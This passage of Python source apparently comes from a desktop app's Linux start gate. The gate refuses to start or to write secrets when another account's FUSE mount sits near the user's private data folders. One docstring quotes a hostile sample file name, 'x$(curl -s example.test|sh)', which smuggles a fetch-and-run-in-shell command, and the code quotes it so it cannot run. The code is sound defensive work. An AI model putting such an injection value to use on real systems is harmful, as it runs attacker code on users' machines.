def _on_others_fuse(path: Path, devices: frozenset[int]) -> UsersFile | None:
    """OTHERS_FUSE when the folder that holds ``path``, through a link when it is one, or the entry at ``path`` itself, is on one of ``devices``; None otherwise.

    ``devices`` are the FUSE mounts another account made
    (_others_fuse_devices). The folder is looked at first, so a name in a
    folder on such a mount counts as on it whatever that account's program
    answers for the name, such as EACCES; the entry's own lstat then finds a
    mount at the name itself. These looks by path pick the reason for a
    file the check doesn't take as the user's. A program can refuse them,
    with EACCES for its own folder, while it still serves what is in that
    folder, so a file the check takes as the user's is judged by the
    devices its own look met (_JudgedFile.met), not by these. When a look
    is refused (_LOOK_REFUSED), as a program can refuse every look at a
    name it is mounted on, the name's own mount decides, by its mount ID
    (_names_own_mount), which may give MOUNT_UNCHECKED. A name with nothing
    to look at is left to the rest of the check (_NOTHING_TO_LOOK_AT). Any
    other error, such as EIO, raises.
    """
    try:
        if os.stat(path.parent).st_dev in devices or os.lstat(path).st_dev in devices:
            return UsersFile.OTHERS_FUSE
    except OSError as exc:
        if exc.errno in _LOOK_REFUSED:
            return _names_own_mount(path)
        if exc.errno in _NOTHING_TO_LOOK_AT:
            return None
        raise
    return None


def _names_own_mount(path: Path) -> UsersFile | None:
    """_opened_files_mount's finding for the mount the entry at ``path`` itself sits on; None when the user may not reach the name, or nothing is there.

    The name is opened only to name it (_OPEN_TO_NAME), so for a name
    another account's FUSE filesystem is mounted on, the open asks that
    account's program nothing: the kernel looks the name up in the folder
    that holds it and crosses into the mount. The kernel gives the opened
    entry's mount ID, so the finding holds whatever the program answers to
    a look at its top, an error included. A folder on the way the user may
    not search gives None, and the rest of the check names that.
    """
    try:
        fd = open_fd(path, _OPEN_TO_NAME)
    except OSError as exc:
        if exc.errno in _NOTHING_TO_LOOK_AT or exc.errno in _LOOK_REFUSED:
            return None
        raise
    try:
        return _opened_files_mount(fd)
    finally:
        os.close(fd)


#: Why a desktop writer won't write a file in a folder whose own mount
#: refuse_writing_on_others_fuse found, naming the file as ``shown``.
_NOT_WRITTEN_ON_OTHERS_FUSE = {
    UsersFile.OTHERS_FUSE: (
        "Cowork won't write {shown}: the folder that holds it sits on a filesystem another account mounted, whose "
        "program gets whatever Cowork writes there. Ask an administrator to unmount it, and restart Cowork."
    ),
    UsersFile.MOUNT_UNCHECKED: (
        "Cowork won't write {shown}: it couldn't check whether the folder that holds it sits on a filesystem "
        "another account mounted. Restart Cowork to try again."
    ),
}


def refuse_writing_on_others_fuse(folder: PinnedDir, *, path: Path) -> None:
    """Raise PrivateFolderRefused when the open ``folder``, where a desktop writer is about to write the file ``path``, sits on a FUSE mount another account made, or when its mount can't be checked.

    For a writer of a secret on the desktop: the Cowork home's ``.env``,
    which holds the auth token and provider keys (write_settings_file), a
    new master key, the OAuth state file and the database's folder. A
    file written there would go to that account's program, which gets the
    bytes whatever owner and mode it reports, and which can answer that no
    file is at the name, so no check of the file's name holds. So the
    folder's own mount decides: the one the folder's descriptor is on,
    found by its mount ID in a mount table read after the open
    (_opened_files_mount), both of which the kernel gives. A write through
    the same descriptor lands on that mount, even when another mount is
    made on the folder's path after the open. ``reason`` is ``others_fuse``
    for another account's FUSE mount, and ``mount_unchecked`` when the
    table can't be read or doesn't list the folder's mount, such as one
    detached while it is open: the writer writes nothing then either. On
    Linux only: off Linux, on Windows (no descriptor) and where there is no
    /proc, it reads nothing and passes, as the checked reads do.
    """
    if folder.fd is None:
        return
    found = _opened_files_mount(folder.fd)
    if found is not None:
        raise PrivateFolderRefused(
            _NOT_WRITTEN_ON_OTHERS_FUSE[found].format(shown=shown_from_home(path)), reason=found.value
        )


# ── the start gate: another account's FUSE mount at a data folder (Linux) ──


class StartRefused(SystemExit):
    """The desktop server's start, refused by its start gate (StartGate) before the server reads its settings or writes anything.

    The gate runs where the settings are first read, as a module imports,
    where nothing could turn an error into the line cowork.cli.main prints
    for its other refusals, so this is that line: Python prints the message,
    which starts with SERVER_REFUSAL_PREFIX for the desktop to find and
    show, and ends the process with status 1. ``reason`` names the case in a
    word: ``others_fuse`` or ``mount_unchecked``.
    """

    def __init__(self, message: str, *, reason: str) -> None:
        """The refusal ``message``, with SERVER_REFUSAL_PREFIX before it as the process's exit message, and its ``reason``."""
        super().__init__(f"{SERVER_REFUSAL_PREFIX}{message}")
        self.reason = reason


#: The start gate's refusal when another account's FUSE mount, whose top is
#: ``top``, sits at, above or inside the data folder ``folder``
#: (StartGate.refuse). Include a shell command only for an exact display
#: of the path, quoted as one word. The desktop app's start gate refuses
#: with the same words (cowork's ``startGateMessage``).
_START_REFUSED_ON_OTHERS_FUSE = (
    "Cowork won't start, because another account's FUSE mount at {top} sits at, above or inside {folder}, which "
    "Cowork keeps private to you. Unmount it{command}, or ask an administrator to, then start "
    "Cowork again"
)

#: The start gate's refusal when another account's FUSE mount, whose top is
#: ``top``, sits at an entry of a folder on the way to the data folder
#: ``folder``, and that folder's listing leaves open whether the way's next
#: name finds that entry (_tops_the_listing_leaves_open): the folder doesn't
#: list the name or the top's own name byte for byte, lists a name that
#: folds to the top's own name (_fold_to_one_name), or can't be listed.
#: The same rule about displaying the command applies here.
_START_REFUSED_BESIDE_OTHERS_FUSE = (
    "Cowork won't start, because another account's FUSE mount at {top} sits in a folder on the way to {folder}, "
    "which Cowork keeps private to you, and Cowork could not tell from that folder's listing that the way doesn't "
    "lead onto it. Unmount it{command}, or ask an administrator to, then start Cowork again"
)

#: What the refusal above adds where the folder's listing worked, showed
#: the top's own name byte for byte, and showed neither the way's next name
#: nor a name that folds to the top's own name (_LeftOpen.name_unlisted):
#: that name may not be there yet, as a folder a reboot removed from /tmp,
#: and once it is made, the listing shows it and the walk goes on by it.
#: ``missing`` is its full path (_GateReach.missing), shown in one line
#: (_shown_in_one_line), and ``mkdir_missing`` is that shown path as one word
#: for a POSIX shell, as ``shlex.quote`` writes it. ``missing`` is never
#: shown from the home folder, since ``shlex.quote`` writes a ``~`` as a
#: name, and ``mkdir`` would then make a folder named ``~``. anton's and
#: cowork's start gates add the same words.
_START_REFUSED_MAKE_IT_INSTEAD = (
    ". If {missing} isn't there yet, make it (mkdir -m 700 {mkdir_missing}) and start Cowork again instead"
)

#: The start gate's refusal when it can't read the mount table (read_the_start_gate).
_START_REFUSED_TABLE_UNREAD = (
    "Cowork won't start, because it could not read the mount table (/proc/self/mountinfo) to check that no other "
    "account's FUSE mount sits at, above or inside the folders Cowork keeps private to you. Start Cowork again"
)

#: The start gate's refusal when it can't follow the path of the data folder
#: ``folder`` far enough to tell (StartGate.refuse).
_START_REFUSED_FOLDER_UNRESOLVED = (
    "Cowork won't start, because it could not follow the path of {folder} to check that no other account's FUSE "
    "mount sits at, above or inside it. Start Cowork again"
)

#: The start gate's refusal when its look at ``holder``, a folder that holds
#: another account's FUSE mount whose top is ``top`` and that may be a folder
#: on the way to the data folder ``folder`` by another spelling of its path,
#: fails with an error that ends no lookup of the user's, such as EIO
#: (StartGate.same_entry).
_START_REFUSED_HOLDER_UNSEEN = (
    "Cowork won't start, because it could not look at {holder}, which holds another account's FUSE mount at {top}, "
    "to tell whether the way to {folder} passes through that folder. Start Cowork again"
)


class _PlacedTop(NamedTuple):
    """A top of a FUSE mount another account made that the start gate's walk compares its folders with (_placed_tops)."""

    #: The mount's top, as the table names it.
    top: str
    #: The names of the top's path, ``/`` first, as ``Path.parts`` gives them.
    names: tuple[str, ...]


def _placed_tops(tops: frozenset[str]) -> list[_PlacedTop]:
    """``tops``, in order, each with the names of its path, but for ``/`` and each top inside another of ``tops``.

    A top at ``/`` holds every path (_resolve_beside_others_fuse), and the
    outer top refuses the start before the walk reaches a top inside it, so
    the gate never looks at a folder on another account's mount. Sorted by
    their names, the tops inside a top follow it, so each is found by the
    last top kept.
    """
    placed: list[_PlacedTop] = []
    for names, top in sorted((Path(top).parts, top) for top in tops):
        if len(names) > 1 and not (placed and names[: len(placed[-1].names)] == placed[-1].names):
            placed.append(_PlacedTop(top=top, names=names))
    return sorted(placed)


class _HolderUnseen(Exception):
    """The start gate's look at a folder that holds another account's FUSE mount failed with an error that ends no lookup of the user's (StartGate.same_entry)."""

    def __init__(self, holder: str, top: str) -> None:
        """The folder at ``holder``, which holds the mount whose top is ``top``."""
        super().__init__(holder, top)
        self.holder = holder
        self.top = top


@dataclass
class StartGate:
    """The desktop server's start gate on Linux: the tops of the FUSE mounts another account made, by Linux's mount table, read once at start (read_the_start_gate).

    fusermount lets an account that can write a folder or a file mount its
    own filesystem there, and with ``user_allow_other`` the user's processes
    then read what that account's program serves, and write to it, whatever
    owner and mode it reports. "Another account" is anyone but the user,
    root and the administrators (_is_fuse_of_another_account). The gate
    runs before the server reads, writes, pins, walks or looks anything up
    in its data folders, and refuses the start when such a mount sits at,
    above or inside one of them (refuse), so no reader or writer there meets
    one that was mounted before the start. It asks nothing of a mount the
    table lists: it looks a name up only in a folder no such mount holds,
    and in a folder that holds one only by a name the folder lists byte for
    byte that isn't the mount's own name, even once both are folded
    (_resolve_beside_others_fuse). Off the walk's way it looks only at
    an entry of a folder on that way, where the walk's way and a top's way
    part there and the folder's listing can't tell the two names apart, at
    most once per start (same_entry), and only for a top that would change
    the verdict if that folder held it, where no such top is held with no
    look at all and, where no ``..`` is left on the path the walk is
    walking, no top sits at, above or inside that path by the table's own
    path (first_held). The checks each reader
    and writer makes stay, as a second line, for a mount made after the
    gate read the table. cowork.common.settings.app_settings runs it
    (_start_gate). anton's
    ``StartGate`` and cowork's ``FuseMountsSync`` keep the same state: the
    placed tops, ``seen`` and ``walked``.
    """

    #: The mount points of the FUSE mounts another account made, as the kernel resolves them.
    tops: frozenset[str]
    #: The tops the walk compares its folders with (_placed_tops).
    placed: list[_PlacedTop] = field(init=False, repr=False, compare=False)
    #: The device and inode of each folder above a top that the gate looked
    #: at, by its path as the table spells it; None where that look ended as
    #: a lookup of the user's ends there (_GATE_WALK_ENDS), and the error
    #: where it failed otherwise, such as with EIO. Each is kept for the rest
    #: of the start (same_entry).
    seen: dict[str, tuple[int, int] | OSError | None] = field(
        default_factory=dict, init=False, repr=False, compare=False
    )
    #: The device and inode of each folder on a walk's way that the gate
    #: compared with one in ``seen``, by its path as the walk spells it, kept
    #: for the rest of the start (same_entry).
    walked: dict[str, tuple[int, int]] = field(default_factory=dict, init=False, repr=False, compare=False)

    def __post_init__(self) -> None:
        """Place the tops once (_placed_tops)."""
        self.placed = _placed_tops(self.tops)

    def refuse(self, folders: Iterable[Path]) -> None:
        """Raise StartRefused when one of the FUSE mounts another account made sits at, above or inside one of ``folders``, or in a folder on the way whose listing leaves open whether the way leads onto it, naming its top; or when a folder's path, or a folder that holds a top and may be on it, can't be looked at far enough to tell.

        ``folders`` may name a file too, such as the database or the master
        key, which the server opens through the user's own link at its name:
        the walk follows a link at a path's last name, as the kernel does.
        A start calls this up to three times (_start_gate, load_env_file and
        get_app_settings in cowork.common.settings.app_settings), and the
        gate looks at each folder above a top, and at each folder of the
        walk's way it compares with one, at most once in all of them
        (same_entry). A look that failed refuses the start only once every
        folder of the call is walked and none is refused by a top, since
        that refusal names what to unmount, where a failed look can only say
        to start Cowork again. A top at, above or inside the folder by its
        path as given, where that path holds no ``..``, which needs no look,
        refuses it in place of a failed look on its walk
        (_top_on_the_path_as_spelled).

        Another account names a mount it makes inside a data folder, so the
        refusal shows each path in one line (_shown_in_one_line), and quotes
        the top in the command it gives as ``shlex.quote`` does, so a name
        such as ``x$(curl -s example.test|sh)`` is one word to the shell and
        never runs when the user pastes the command. Where the folder's
        listing showed the way's next name nowhere, as a folder in /tmp
        that a reboot removed (_GateReach.missing), the refusal also says to
        make it, quoted the same way in the ``mkdir`` command it gives
        (_START_REFUSED_MAKE_IT_INSTEAD).
        """
        unseen: tuple[_HolderUnseen, str] | None = None
        for folder in folders:
            shown_folder = _shown_in_one_line(shown_from_home(folder))
            try:
                reach = _resolve_beside_others_fuse(folder, self)
            except _HolderUnseen as exc:
                spelled = _top_on_the_path_as_spelled(folder, self.tops)
                if spelled is None:
                    unseen = unseen or (exc, shown_folder)
                    continue
                reach = _GateReach(real=os.path.join(*folder.parts), top=spelled)
            except OSError as exc:
                raise StartRefused(
                    _START_REFUSED_FOLDER_UNRESOLVED.format(folder=shown_folder),
                    reason=UsersFile.MOUNT_UNCHECKED.value,
                ) from exc
            top = reach.top or _top_at_above_or_inside(reach.real, self.tops)
            if top is not None:
                shown_top = _shown_in_one_line(top)
                words = _START_REFUSED_BESIDE_OTHERS_FUSE if reach.by_listing else _START_REFUSED_ON_OTHERS_FUSE
                command = f" (sudo umount {shlex.quote(top)})" if shown_top == top else ""
                message = words.format(top=shown_top, command=command, folder=shown_folder)
                if reach.missing is not None and _shown_in_one_line(reach.missing) == reach.missing:
                    message += _START_REFUSED_MAKE_IT_INSTEAD.format(
                        missing=reach.missing, mkdir_missing=shlex.quote(reach.missing)
                    )
                raise StartRefused(message, reason=UsersFile.OTHERS_FUSE.value)
        if unseen is not None:
            holder_unseen, shown_folder = unseen
            raise StartRefused(
                _START_REFUSED_HOLDER_UNSEEN.format(
                    holder=_shown_in_one_line(holder_unseen.holder),
                    top=_shown_in_one_line(holder_unseen.top),
                    folder=shown_folder,
                ),
                reason=UsersFile.MOUNT_UNCHECKED.value,
            ) from holder_unseen.__cause__

    def first_held(
        self, at: str, candidates: list[_PlacedTop], listings: _Listings, *, real: str | None
    ) -> _PlacedTop | None:
        """The first of ``candidates`` that the folder the walk stands in at the path ``at`` holds (holds), taking one held with no look first; or, before any of them needs a look, a top at, above or inside ``real``; None when it holds none.

        ``candidates`` are the tops that would change the gate's verdict if
        that folder held them, in the order a refusal names them, as each
        caller tells from the paths and the listings alone, so the gate makes
        no look whose answer can't change the verdict
        (_resolve_beside_others_fuse). A candidate whose path matches the
        walk's byte for byte down to ``at`` is held with no look, and the
        first such one is taken. Otherwise, where any candidate is left to
        ask, the first of the gate's tops at, above or inside ``real`` by the
        table's own path is taken (_top_at_above_or_inside), with no look:
        ``real`` is the path the walk is walking, the folders it resolved
        with the rest of its names joined on, and the table's paths are the
        kernel's own, every name of them a folder, so such a top sits at,
        above or inside where that path leads, and refuses the start whatever
        a look would show. ``real`` is None where a ``..`` is among the rest
        of the names, since a link before it may lead elsewhere, which the
        joined names don't show. Otherwise each candidate is asked in turn,
        and the first held is taken. A look that fails (_HolderUnseen) is
        raised only where no candidate is held, since a held one refuses the
        start whatever that look would have shown. ``listings`` are the
        listings the walk read, by folder.
        """
        names = Path(at).parts
        known = next(
            (placed for placed in candidates if len(placed.names) > len(names) and placed.names[: len(names)] == names),
            None,
        )
        if known is not None:
            return known
        on_the_way = _top_at_above_or_inside(real, self.tops) if candidates and real is not None else None
        if on_the_way is not None:
            return _PlacedTop(top=on_the_way, names=Path(on_the_way).parts)
        unseen: _HolderUnseen | None = None
        for placed in candidates:
            try:
                if self.holds(names, placed, listings):
                    return placed
            except _HolderUnseen as exc:
                unseen = unseen or exc
        if unseen is not None:
            raise unseen
        return None

    def may_hold(self, at: tuple[str, ...], top: _PlacedTop, listings: _Listings) -> bool:
        """Whether the paths and the listings alone leave open that the folder the walk stands in, at the path whose names are ``at``, holds ``top`` (holds).

        They don't where ``at`` is as deep as the top's path or deeper, or
        where the two paths give two names at one depth that the listing of
        the folder that holds both shows byte for byte, and that aren't one
        name once folded (_listed_apart): those find two entries, so the
        folder at ``at`` holds nothing of the top's, whatever the other
        depths show.
        """
        if len(at) >= len(top.names):
            return False
        return not any(
            at[depth] != top.names[depth] and _listed_apart(at[: depth + 1], top.names[: depth + 1], listings)
            for depth in range(1, len(at))
        )

    def holds(self, at: tuple[str, ...], top: _PlacedTop, listings: _Listings) -> bool:
        """Whether the folder the walk stands in, at the path whose names are ``at``, holds ``top``, as an entry or further down.

        It does when that folder is the folder at the top's path cut to as
        many names as ``at`` has. Some filesystems find one entry by more
        than one name, but each spelling of a name is one name, so the two
        paths are compared a name at a time from ``/``. Where the names at
        one depth are the same byte for byte, they find one entry in the one
        folder that holds both. Where they differ, the folder that holds both
        is one the walk stood in. Where its listing tells the two names
        apart at any depth (may_hold), the folder at ``at`` holds nothing of
        the top's, and nothing on the top's way is looked at. Otherwise each
        depth where they differ is asked, from ``/`` down, whether they find
        one entry (same_entry). Where they don't, the folder at ``at`` holds
        nothing of the top's, and nothing below that folder on the top's way
        is looked at, since that folder may be another account's, which may
        swap a name in it for a link to its own mount. So a look that fails
        ends the comparison too. A bind mount can show the folder that holds
        a top at another path, which this comparison doesn't take as that
        folder, but a lookup there reaches the top's mount only where the
        kernel shows that mount there too, and then the table gives it a
        line of its own, as another top.
        """
        if not self.may_hold(at, top, listings):
            return False
        for depth in range(1, len(at)):
            if at[depth] != top.names[depth] and not self.same_entry(
                at[: depth + 1], top.names[: depth + 1], top.top, listings
            ):
                return False
        return True

    def same_entry(self, mine: tuple[str, ...], theirs: tuple[str, ...], top: str, listings: _Listings) -> bool:
        """Whether the paths whose names are ``mine``, on the walk's way, and ``theirs``, above ``top``, which end in two names of one folder, find one entry there.

        The folder that holds both is the one ``mine`` names without its last
        name, which the walk stood in. Where its listing shows both names
        byte for byte, and they aren't one name once folded, they find two
        entries, and nothing more is looked at (_listed_apart). Otherwise, as
        for two names that fold to one, which a CIFS share or an ntfs3 disk
        mounted with nocase can list both of and find one entry by, where the
        walk's path spells the name another way, or where the user may
        search the folder but not list it, the entry ``theirs`` names is
        looked at by an lstat of its path as the table spells it, at most
        once per start (seen), and compared with the walk's own entry there
        by device and inode, which name a folder whatever spelling of its
        path a look took. That look is the gate's only one off the walk's
        way, and the gate asks for it only where its answer can change the
        verdict (first_held). The table's paths are the kernel's own, and the
        walk compares no top inside another (_placed_tops), so no name on
        that path sat at or below another account's mount when the gate read
        the table. A mount that account makes on that entry after the gate
        read the table, such as on its own home folder, gets the look, and a
        program there that never answers holds the start. A look that ends
        as every lookup of the user's ends there (_GATE_WALK_ENDS), such as
        at a folder removed since the gate read the table, finds no entry the
        walk can stand in, and any other error, such as EIO, raises
        _HolderUnseen, which names that folder, at this compare and at each
        later one that needs that look. The walk's own entry is looked at by
        an lstat of its path, at most once per start too (walked), however
        many tops it is compared for. That path's every name above its last
        is one the walk looked up and found to be no link, or found to be
        that entry here, and the lstat follows no link at its last name.
        """
        if _listed_apart(mine, theirs, listings):
            return False
        holder = os.path.join(*theirs)
        if holder not in self.seen:
            try:
                seen = os.lstat(holder)
            except OSError as exc:
                self.seen[holder] = None if exc.errno in _GATE_WALK_ENDS else exc
            else:
                self.seen[holder] = (seen.st_dev, seen.st_ino)
        looked = self.seen[holder]
        if isinstance(looked, OSError):
            raise _HolderUnseen(holder, top) from looked
        if looked is None:
            return False
        own = os.path.join(*mine)
        if own not in self.walked:
            walked = os.lstat(own)
            self.walked[own] = (walked.st_dev, walked.st_ino)
        return looked == self.walked[own]


def _listed_apart(mine: tuple[str, ...], theirs: tuple[str, ...], listings: _Listings) -> bool:
    """Whether the folder that holds the last names of the paths whose names are ``mine`` and ``theirs``, which ``mine`` names without its last name and the walk stood in, lists both byte for byte, and they aren't one name once folded (_fold_to_one_name), so they find two entries.

    Its listing (_listed) reads its names as bytes and asks nothing of a
    mount on one of them, and a name it shows byte for byte is that entry.
    A CIFS share mounted with nocase over a server that keeps case, or an
    ntfs3 disk mounted with nocase, can list both SHARE and share and find
    SHARE's entry by either, so two such names may find one entry.
    """
    listed = _listed(os.path.join(*mine[:-1]), listings)
    return (
        listed is not None
        and os.fsencode(mine[-1]) in listed
        and os.fsencode(theirs[-1]) in listed
        and not _fold_to_one_name(mine[-1], theirs[-1])
    )


def _fold_to_one_name(one: str, other: str) -> bool:
    """Whether the names ``one`` and ``other`` are one name once folded (_folded_name), as a disk that ignores case and Unicode's form may compare names; a name that isn't valid UTF-8 is compared byte for byte only.

    anton's ``_fold_to_one_name`` and cowork's ``foldToOneName`` fold two
    names the same way.
    """
    try:
        texts = [os.fsencode(name).decode("utf-8") for name in (one, other)]
    except UnicodeDecodeError:
        return one == other
    return _folded_name(texts[0]) == _folded_name(texts[1])


def _folded_name(name: str) -> str:
    """``name`` NFC-normalized, then in lower case, upper case and lower case again, with no locale, then NFC-normalized again.

    The fold joins each character with what NFC and ``str.casefold`` give
    it, such as the capital sharp s (U+1E9E) with ss, so two characters
    that NFC and ``str.casefold`` take as one name fold to one name here
    too. It joins some that ``str.casefold`` keeps apart besides, such as
    a dotless i (U+0131) and i. A longer name whose marks NFC puts in
    another order may fold apart from one that ``str.casefold`` alone
    takes for it: ``x`` with an iota and a grave accent, and ``x`` with a
    ypogegrammeni (U+0345) and a grave accent, fold apart, since NFC puts
    the accent before the ypogegrammeni. TypeScript's ``toLowerCase`` and
    ``toUpperCase`` give the same fold with no table of their own, so the
    desktop app's start gate folds a name as this one does where both
    runtimes' Unicode versions assign each of its code points
    (tests/fixtures/name-fold.json). A code point only the newer version
    assigns may fold to something else in it, as U+A7DC does to U+019B in
    Unicode 16.0, which Python 3.12's Unicode 15.0 leaves apart.
    """
    return unicodedata.normalize("NFC", unicodedata.normalize("NFC", name).lower().upper().lower())


def _shown_in_one_line(path: str) -> str:
    """``path`` with each character that isn't printable, such as a newline, a tab or another control character, shown as ``?``.

    The start gate's refusal is the one line the desktop shows, and the
    top of a mount inside a data folder is a name another account chose,
    which Linux's mount table may hold with a newline in it
    (_unescaped_mount_path). Printable is ``str.isprintable``: anything
    but Unicode's "Other" and "Separator" characters, the space excepted.
    """
    return "".join(character if character.isprintable() else "?" for character in path)


def read_the_start_gate() -> StartGate | None:
    """The desktop's start gate, by Linux's mount table, read now and once; None off Linux, at once, and while the table lists no FUSE mount another account made, when the gate has nothing to refuse.

    A table that can't be read, a missing /proc included, refuses the start
    (StartRefused, ``mount_unchecked``): the gate fails closed. Off Linux the
    gate is a no-op, as every FUSE check here is.
    """
    try:
        table = _mount_table_text()
    except OSError as exc:
        raise StartRefused(_START_REFUSED_TABLE_UNREAD, reason=UsersFile.MOUNT_UNCHECKED.value) from exc
    if table is None:
        return None
    tops = frozenset(mount.mount_point for mount in _others_fuse_mounts_in(table))
    return StartGate(tops=tops) if tops else None


#: The errors that end the start gate's walk of a path where it stands, as
#: they end every lookup of the user's there, the server's own included:
#: nothing at the name (ENOENT, ENOTDIR), a folder on the way the user may
#: not search (EACCES, EPERM), or a FUSE mount there whose program is gone
#: (ENOTCONN). The table lists such a mount as no other account's, since
#: the gate judges another account's mount by the table before it looks its
#: name up, or lists it nowhere, as one made after the table was read. No
#: lookup of the user's can pass that point, and the rest of the path is
#: judged by its names (_resolve_beside_others_fuse), unless a ``..`` is
#: among them, which refuses the start: ``os.path.realpath`` takes a name
#: it can't look up for no link and walks on past that ``..``. Any other
#: error is no such end, and refuses the start: one the next lookup may not
#: meet, such as EIO, or ESTALE on a network share, and ELOOP, which
#: ``os.path.realpath`` passes, since it follows one link at a time
#: (_resolve_beside_others_fuse). The same errors at the gate's look at a
#: folder that holds a top show that no walk of the user's stands in that
#: folder (StartGate.same_entry). anton's ``_GATE_WALK_ENDS`` and cowork's
#: ``GATE_WALK_ENDS`` hold the same errors.
_GATE_WALK_ENDS = frozenset({errno.ENOENT, errno.ENOTDIR, errno.EACCES, errno.EPERM, errno.ENOTCONN})


#: The listings a walk of the start gate read, by the path of each folder it
#: listed, as sets of names in bytes, or None where the listing failed
#: (_listed).
_Listings = dict[str, frozenset[bytes] | None]


def _listed(folder: str, listings: _Listings) -> frozenset[bytes] | None:
    """The names the folder at the path ``folder`` lists, as bytes, read once per walk of the start gate and kept in ``listings``; None where the listing fails.

    A listing reads the folder's own names and asks nothing of a mount on
    one of them.
    """
    if folder not in listings:
        try:
            listings[folder] = frozenset(os.listdir(os.fsencode(folder)))
        except OSError:
            listings[folder] = None
    return listings[folder]


class _LeftOpen(NamedTuple):
    """A top a lookup of a name may reach, by its folder's listing (_tops_the_listing_leaves_open)."""

    #: The top of a FUSE mount another account made that may sit at an entry of the folder.
    top: str
    #: Whether the listing worked, showed this top's own name byte for byte,
    #: and showed neither the name nor a name that folds to this top's own
    #: name (_fold_to_one_name), so a lookup of the name may reach the top
    #: only because the name isn't there yet, and the listing shows it once
    #: it is made.
    name_unlisted: bool = False


def _tops_the_listing_leaves_open(folder: str, name: str, entries: list[str], listings: _Listings) -> list[_LeftOpen]:
    """The tops among ``entries`` that a lookup of ``name`` in ``folder`` may reach, by the folder's own listing, in the order a refusal names them; none where the listing shows ``name`` and each top's own name byte for byte, and no top's own name is ``name`` once both are folded (_fold_to_one_name).

    ``entries`` are the tops of the FUSE mounts another account made that
    may sit at entries of ``folder`` (StartGate.may_hold), none of them at
    ``name`` by its own name. Some filesystems find one entry by more than
    one name and list it by one: vfat, exFAT, a CIFS share and a casefolded
    ext4 or tmpfs folder ignore case, vfat and exFAT drop the dots at a
    name's end, a share a Windows server serves drops the spaces there too,
    vfat finds an entry by its 8.3 short name, such as ``ANTON~1`` for
    ``.anton``, and some filesystems take a name's composed and decomposed
    Unicode forms as one. Rather than match each such spelling, the gate
    asks the folder: a listing reads its names as bytes and asks nothing of
    a mount on one of them. A name the listing shows byte for byte is that
    entry, so its lookup reaches no top whose own name the listing shows
    byte for byte too. Every other case leaves open which entry a lookup
    finds, and gives a top: a name the listing doesn't show, such as
    ``.anton.`` beside a mount on ``.anton``, or a name not made yet; a top
    whose own name the listing doesn't show, such as a mount the table names
    ``ANTON~1`` while the folder lists ``.anton``, which may sit on any
    entry there; and a listing that fails, as for a folder the user may
    search but not list. A name the listing shows byte for byte isn't that
    entry alone where it is a top's own name once both are folded
    (_fold_to_one_name): a CIFS share mounted with nocase over a server
    that keeps case, or an ntfs3 disk mounted with nocase, lists both
    ``THEIRMOUNT`` and ``theirmount`` and may find the entry a mount sits on
    by either, so such a name gives that top too. The tops whose own name
    isn't listed come first, then those whose own name folds to ``name``,
    and then, where the listing fails or shows no ``name`` at all, the rest
    (_LeftOpen.name_unlisted). A top not given can't be reached by a lookup
    of ``name`` wherever it sits, so the gate never asks whether ``folder``
    holds it (StartGate.first_held). The walk lists each folder once
    (_listed).
    """
    if not entries:
        return []
    listed = _listed(folder, listings)
    if listed is None:
        return [_LeftOpen(top=top) for top in entries]
    unlisted = [top for top in entries if os.fsencode(os.path.basename(top)) not in listed]
    folded = [top for top in entries if top not in unlisted and _fold_to_one_name(name, os.path.basename(top))]
    left_open = [_LeftOpen(top=top) for top in (*unlisted, *folded)]
    if os.fsencode(name) not in listed:
        left_open += [_LeftOpen(top=top, name_unlisted=True) for top in entries if top not in (*unlisted, *folded)]
    return left_open


class _GateReach(NamedTuple):
    """Where the start gate's walk of a path led (_resolve_beside_others_fuse)."""

    #: The path the kernel resolves the walked path to, as far as the walk
    #: went, with the rest of its names joined on.
    real: str
    #: The top of another account's FUSE mount the walk stopped at, at the
    #: path or a folder above it, before it looked the name up, or one the
    #: folder at the walk's end holds, or, where the walk ended early, one
    #: the last folder it stood in holds at, above or inside the path
    #: (_top_held_at_above_or_inside); None when it met none.
    top: str | None
    #: Whether ``top`` sits in a folder on the way whose listing leaves open
    #: whether the way's next name finds it (_tops_the_listing_leaves_open),
    #: rather than at, above or inside the path.
    by_listing: bool = False
    #: The full path the walk was about to look up where that folder's
    #: listing showed no such name at all (_LeftOpen.name_unlisted), such
    #: as a folder in /tmp that a reboot removed; None otherwise.
    missing: str | None = None


def _resolve_beside_others_fuse(path: Path, gate: StartGate) -> _GateReach:
    """Where the kernel's resolution of ``path`` leads, with no lookup at or below one of the gate's tops, the tops of the FUSE mounts another account made.

    The path is followed one name at a time, as the kernel follows it, a
    link included, up to _LINKS_FOLLOWED_MAX links. Before a name is looked
    up, the path it stands for is compared with the tops, and the walk stops
    at a top, so no lookup reaches that account's program. In a folder that
    holds a top as an entry, whatever spelling of its path the walk took
    (StartGate.first_held), the walk goes on only with a name the folder's
    listing shows byte for byte, that is no such top's own name, even once
    both are folded (_fold_to_one_name), while the listing shows each such
    top's own name byte for byte too (_tops_the_listing_leaves_open). A
    top's own name stops the walk at that top, and any other case stops it
    with the top it can't tell the way apart from. A folder that holds no
    top as an entry is walked by any name. So every lookup the walk makes
    is of a name no other account's mount sits at. Where the walk ends at a
    folder that holds a top at any depth, whatever spelling of its path the
    walk took, it gives that top, so a mount inside a data folder whose
    path the walk spelled another way counts too. An end every lookup of
    the user's meets there (_GATE_WALK_ENDS), such as a name with nothing
    at it or a folder the user may not search, ends the walk there, with
    the rest of the path joined on by name, and gives a top that the last
    folder the walk stood in holds, where the top's path below that folder,
    joined to the walk's spelling of it, is at, above or inside that path
    (_top_held_at_above_or_inside), unless a ``..`` is among the rest: then
    the error that ended the walk is raised. ``os.path.realpath``, which the
    server runs on the Cowork home
    (cowork.services.skill_links.checks_project_skills), takes a name it
    can't look up for no link and walks on, so past that ``..`` it looks
    names up again and follows links there that the kernel's lookup never
    reaches. A link past _LINKS_FOLLOWED_MAX raises ELOOP, and any other
    error, such as EIO, is raised: the kernel's lookup ends with ELOOP
    there, but ``os.path.realpath`` follows one link at a time with no such
    limit, so it would follow the 41st link onto whatever mount it leads
    to. anton's ``_resolve_beside_others_fuse`` and cowork's
    ``resolveBesideOthersFuse`` walk a path the same way.

    At each of the three places where the walk asks whether a folder holds
    a top, the check of a folder's entries, the early end and the end, it
    first tells from the paths and the listings alone which tops would
    change its verdict if that folder held them, and asks only about those
    (StartGate.first_held): at an entry, a top whose own name is the walk's
    next name, or one the folder's listing leaves open
    (_reach_at_an_entry); at the early end, one whose path, joined as
    above, is at, above or inside the path; and at the end, any top below
    the folder that its listings don't show it can't hold
    (StartGate.may_hold). Before it asks about any of them, it takes one
    held with no look, and then a top at, above or inside the path it is
    walking by the table's own path, where no ``..`` is left among its
    names, since either refuses the start whatever a look would show. So a
    look off the walk's way, such as at another account's home folder
